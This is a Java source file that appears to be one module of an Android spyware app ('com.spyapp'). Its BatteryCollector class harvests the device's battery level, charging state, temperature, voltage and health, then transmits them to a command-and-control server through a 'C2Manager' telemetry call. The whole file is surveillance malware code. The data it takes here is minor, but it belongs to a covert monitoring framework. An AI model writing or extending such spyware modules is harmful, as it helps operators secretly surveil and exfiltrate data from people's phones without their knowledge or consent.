package com.spyapp.collector;

import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.BatteryManager;
import android.util.Log;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * Battery Status Collector
 * Harvests battery level, temperature, charging status
 */
public class BatteryCollector {
    
    private static final String TAG = "BatteryCollector";
    private final Context context;
    private final C2Manager c2Manager;
    
    public BatteryCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Collects current battery status
     */
    public void collect() {
        try {
            IntentFilter intentFilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = context.registerReceiver(null, intentFilter);
            
            if (batteryStatus != null) {
                JSONObject json = new JSONObject();
                
                int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                float batteryPercent = (level / (float) scale) * 100;
                
                int status = batteryStatus.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
                boolean isCharging = status == BatteryManager.BATTERY_STATUS_CHARGING ||
                                    status == BatteryManager.BATTERY_STATUS_FULL;
                
                int chargePlug = batteryStatus.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1);
                boolean usbCharge = chargePlug == BatteryManager.BATTERY_PLUGGED_USB;
                boolean acCharge = chargePlug == BatteryManager.BATTERY_PLUGGED_AC;
                
                int temp = batteryStatus.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, -1);
                int voltage = batteryStatus.getIntExtra(BatteryManager.EXTRA_VOLTAGE, -1);
                
                json.put("level_percent", batteryPercent);
                json.put("is_charging", isCharging);
                json.put("usb_charge", usbCharge);
                json.put("ac_charge", acCharge);
                json.put("temperature_celsius", temp / 10.0);
                json.put("voltage_mv", voltage);
                json.put("status", getStatusString(status));
                json.put("health", getHealthString(
                    batteryStatus.getIntExtra(BatteryManager.EXTRA_HEALTH, -1)
                ));
                
                c2Manager.sendTelemetry("battery", json);
                Log.d(TAG, "Battery info transmitted: " + batteryPercent + "%");
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect battery info", e);
        }
    }
    
    private String getStatusString(int status) {
        switch (status) {
            case BatteryManager.BATTERY_STATUS_CHARGING: return "CHARGING";
            case BatteryManager.BATTERY_STATUS_DISCHARGING: return "DISCHARGING";
            case BatteryManager.BATTERY_STATUS_FULL: return "FULL";
            case BatteryManager.BATTERY_STATUS_NOT_CHARGING: return "NOT_CHARGING";
            default: return "UNKNOWN";
        }
    }
    
    private String getHealthString(int health) {
        switch (health) {
            case BatteryManager.BATTERY_HEALTH_GOOD: return "GOOD";
            case BatteryManager.BATTERY_HEALTH_OVERHEAT: return "OVERHEAT";
            case BatteryManager.BATTERY_HEALTH_DEAD: return "DEAD";
            case BatteryManager.BATTERY_HEALTH_OVER_VOLTAGE: return "OVER_VOLTAGE";
            case BatteryManager.BATTERY_HEALTH_COLD: return "COLD";
            default: return "UNKNOWN";
        }
    }
}
